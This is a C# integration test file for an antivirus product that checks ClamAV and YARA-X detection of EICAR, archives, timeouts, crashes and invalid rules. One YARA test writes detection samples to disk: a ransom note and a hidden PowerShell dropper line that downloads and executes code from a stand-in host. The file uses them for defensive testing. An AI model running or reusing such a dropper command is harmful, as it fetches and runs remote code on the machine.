// Copyright (c) 2026 Eng. Abdullah (meem-code). All rights reserved.
// SILENT GUARD Antivirus — proprietary software. See LICENSE. https://www.facebook.com/meem.code/

using System.IO.Compression;
using SilentGuard.Core.Interfaces;
using SilentGuard.Core.Models;
using SilentGuard.Infrastructure.Services;
using SilentGuard.Scanner.ClamAv;

namespace SilentGuard.IntegrationTests;

public class ClamAvEngineTests
{
    private static readonly EngineScanOptions Options = new() { Timeout = TimeSpan.FromSeconds(60) };

    [EngineFact("clamscan")]
    public async Task Detects_official_eicar_test_file_and_passes_clean_file()
    {
        await using var sb = new Sandbox();
        var eicar = sb.Write("eicar.com", TestEngines.Eicar);
        var clean = sb.Write("notes.txt", "hello world");
        var engine = sb.ClamAv();

        var status = await engine.GetStatusAsync();
        Assert.True(status.Available, status.Message);

        var done = new List<string>();
        var results = await engine.ScanBatchAsync([eicar, clean], Options, done.Add, default);

        Assert.Equal(ScanVerdict.Threat, results[eicar].Verdict);
        Assert.StartsWith(TestEngines.EicarSignatureName, results[eicar].ThreatName, StringComparison.Ordinal);
        Assert.Equal(ScanVerdict.Clean, results[clean].Verdict);
        Assert.Equal(2, done.Count);
    }

    [EngineFact("clamscan")]
    public async Task Paths_with_spaces_colons_and_arabic_names_are_scanned()
    {
        await using var sb = new Sandbox();
        var odd = sb.Write("مجلد عربي/ملف: اختبار (1).com", TestEngines.Eicar);
        var results = await sb.ClamAv().ScanBatchAsync([odd], Options, null, default);
        Assert.Equal(ScanVerdict.Threat, results[odd].Verdict);
    }

    [EngineFact("clamscan")]
    public async Task Missing_file_is_error_not_clean()
    {
        await using var sb = new Sandbox();
        var missing = Path.Combine(sb.Files, "does-not-exist.exe");
        var results = await sb.ClamAv().ScanBatchAsync([missing], Options, null, default);
        Assert.Equal(ScanVerdict.Error, results[missing].Verdict);
    }

    [EngineFact("clamscan")]
    public async Task Eicar_inside_zip_archive_is_detected()
    {
        await using var sb = new Sandbox();
        var zip = Path.Combine(sb.Files, "bundle.zip");
        using (var archive = ZipFile.Open(zip, ZipArchiveMode.Create))
        {
            await using var s = archive.CreateEntry("inner/eicar.com").Open();
            await s.WriteAsync(TestEngines.Eicar);
        }

        var results = await sb.ClamAv().ScanBatchAsync([zip], Options, null, default);
        Assert.Equal(ScanVerdict.Threat, results[zip].Verdict);
    }

    [EngineFact("clamscan")]
    public async Task Archive_exceeding_safe_limits_is_unknown_not_clean()
    {
        await using var sb = new Sandbox();
        var zip = Path.Combine(sb.Files, "big.zip");
        using (var archive = ZipFile.Open(zip, ZipArchiveMode.Create))
        {
            await using var s = archive.CreateEntry("big.bin", CompressionLevel.Optimal).Open();
            await s.WriteAsync(new byte[3 * 1024 * 1024]); // 3 MB inside, compresses to a few KB
        }

        var results = await sb.ClamAv().ScanBatchAsync([zip], Options with { MaxArchiveFileSizeMb = 1, MaxArchiveScanSizeMb = 1 }, null, default);
        Assert.Equal(ScanVerdict.Unknown, results[zip].Verdict);
        Assert.Contains("Limits", results[zip].ThreatName, StringComparison.Ordinal);
    }

    [EngineFact("clamscan")]
    public async Task Without_signatures_engine_reports_unavailable()
    {
        await using var sb = new Sandbox();
        var engine = new ClamAvEngine(new ClamAvOptions { ClamscanPath = TestEngines.Clamscan, DatabaseDirectory = Path.Combine(sb.Root, "empty") }, sb.Runner);
        var status = await engine.GetStatusAsync();
        Assert.False(status.Available);
    }

    [Fact]
    public async Task Missing_engine_binary_yields_unknown_for_every_file()
    {
        await using var sb = new Sandbox();
        var file = sb.Write("a.txt", "x");
        var engine = new ClamAvEngine(new ClamAvOptions { ClamscanPath = null, DatabaseDirectory = sb.Paths.ClamAvDatabaseDirectory }, sb.Runner);
        Assert.False((await engine.GetStatusAsync()).Available);
        var r = await engine.ScanBatchAsync([file], Options, null, default);
        Assert.Equal(ScanVerdict.Unknown, r[file].Verdict);
    }

    [Fact]
    public async Task Engine_timeout_marks_files_as_error()
    {
        await using var sb = new Sandbox();
        var fake = OperatingSystem.IsWindows()
            ? FakeEngine(sb, "@echo off\r\nping -n 31 127.0.0.1 >nul\r\n")
            : FakeEngine(sb, "#!/bin/sh\nsleep 30\n");
        var file = sb.Write("a.txt", "x");
        var engine = sb.ClamAv(fake);
        var sw = System.Diagnostics.Stopwatch.StartNew();
        var r = await engine.ScanBatchAsync([file], Options with { Timeout = TimeSpan.FromSeconds(1) }, null, default);
        Assert.Equal(ScanVerdict.Error, r[file].Verdict);
        Assert.Contains("مهلة", r[file].Details, StringComparison.Ordinal);
        Assert.True(sw.Elapsed < TimeSpan.FromSeconds(15), "timeout must kill the engine process");
    }

    [Fact]
    public async Task Engine_crash_marks_unreported_files_as_error()
    {
        await using var sb = new Sandbox();
        var a = sb.Write("a.txt", "x");
        var b = sb.Write("b.txt", "y");
        // Reports the first file, then dies like a crashed engine.
        var fake = OperatingSystem.IsWindows()
            ? FakeEngine(sb, $"@echo off\r\necho {a}: OK\r\necho LibClamAV Error: cli_loaddb(): segfault 1>&2\r\nexit /b 2\r\n")
            : FakeEngine(sb, $"#!/bin/sh\necho '{a}: OK'\necho 'LibClamAV Error: cli_loaddb(): segfault' >&2\nexit 2\n");
        var r = await sb.ClamAv(fake).ScanBatchAsync([a, b], Options, null, default);
        Assert.Equal(ScanVerdict.Clean, r[a].Verdict);
        Assert.Equal(ScanVerdict.Error, r[b].Verdict);
        Assert.Contains("توقف", r[b].Details, StringComparison.Ordinal);
    }

    [EngineFact("clamd", "clamscan")]
    public async Task Resident_clamd_mode_detects_eicar()
    {
        await using var sb = new Sandbox();
        var port = 33100 + Random.Shared.Next(500);
        await using var host = new ClamdHost(TestEngines.Clamd!, sb.Paths.ClamAvDatabaseDirectory, sb.Paths.ClamAvConfigDirectory, port);
        Assert.True(await host.StartAsync(TimeSpan.FromSeconds(60)), "clamd failed to start");
        var client = new ClamdClient(port: port);
        Assert.StartsWith("ClamAV", await client.VersionAsync(), StringComparison.Ordinal);

        var eicar = sb.Write("eicar.com", TestEngines.Eicar);
        var clean = sb.Write("clean.txt", "nothing here");
        var engine = sb.ClamAv(clamd: client);
        var status = await engine.GetStatusAsync();
        Assert.Contains("clamd", status.Message, StringComparison.Ordinal);
        var r = await engine.ScanBatchAsync([eicar, clean], Options, null, default);
        Assert.Equal(ScanVerdict.Threat, r[eicar].Verdict);
        Assert.Equal(ScanVerdict.Clean, r[clean].Verdict);
    }

    private static string FakeEngine(Sandbox sb, string script)
    {
        var path = Path.Combine(sb.Root, "fake-clamscan-" + Guid.NewGuid().ToString("N")[..6] + (OperatingSystem.IsWindows() ? ".cmd" : string.Empty));
        File.WriteAllText(path, script);
        if (!OperatingSystem.IsWindows())
        {
            File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
        }

        return path;
    }
}

public class YaraXEngineTests
{
    private static readonly EngineScanOptions Options = new() { Timeout = TimeSpan.FromSeconds(60) };

    [EngineFact("yr")]
    public async Task Bundled_rules_compile_and_detect()
    {
        await using var sb = new Sandbox();
        var yara = sb.Yara();
        var status = await yara.GetStatusAsync();
        Assert.True(status.Available, status.Message);

        var eicar = sb.Write("eicar.com", TestEngines.Eicar);
        var note = sb.Write("docs/HOW_TO_DECRYPT.txt",
            "ALL YOUR FILES ARE ENCRYPTED! To get the decryption key pay 0.5 bitcoin. Use Tor Browser to visit our .onion site.");
        var script = sb.Write("dropper.ps1",
            "$c = New-Object Net.WebClient; IEX ($c.DownloadString('http://example.invalid/a')); powershell -w hidden");
        var clean = sb.Write("readme.txt", "This is a normal readme file about encryption at rest.");

        var r = await yara.ScanBatchAsync([eicar, note, script, clean], Options, null, default);
        Assert.Equal(ScanVerdict.Threat, r[eicar].Verdict);
        Assert.Equal("YARA.SG_Test_EICAR", r[eicar].ThreatName);
        Assert.Equal(ScanVerdict.Suspicious, r[note].Verdict);
        Assert.Equal(Severity.High, r[note].Severity);
        Assert.Equal(ScanVerdict.Suspicious, r[script].Verdict);
        Assert.Equal(ScanVerdict.Clean, r[clean].Verdict);
    }

    [EngineFact("yr")]
    public async Task Missing_file_is_error_for_yara()
    {
        await using var sb = new Sandbox();
        var missing = Path.Combine(sb.Files, "gone.bin");
        var r = await sb.Yara().ScanBatchAsync([missing], Options, null, default);
        Assert.Equal(ScanVerdict.Error, r[missing].Verdict);
    }

    [EngineFact("yr")]
    public async Task Invalid_rules_are_reported_not_silently_ignored()
    {
        await using var sb = new Sandbox();
        var rules = Directory.CreateDirectory(Path.Combine(sb.Root, "badrules")).FullName;
        File.WriteAllText(Path.Combine(rules, "bad.yar"), "rule bad { condition: $missing }");
        var yara = sb.Yara(rules);
        Assert.False((await yara.GetStatusAsync()).Available);
        Assert.NotNull(await yara.ValidateRulesAsync(rules));
        Assert.Null(await yara.ValidateRulesAsync(TestEngines.RulesDirectory));

        var f = sb.Write("x.txt", "x");
        var r = await yara.ScanBatchAsync([f], Options, null, default);
        Assert.Equal(ScanVerdict.Error, r[f].Verdict);
    }
}
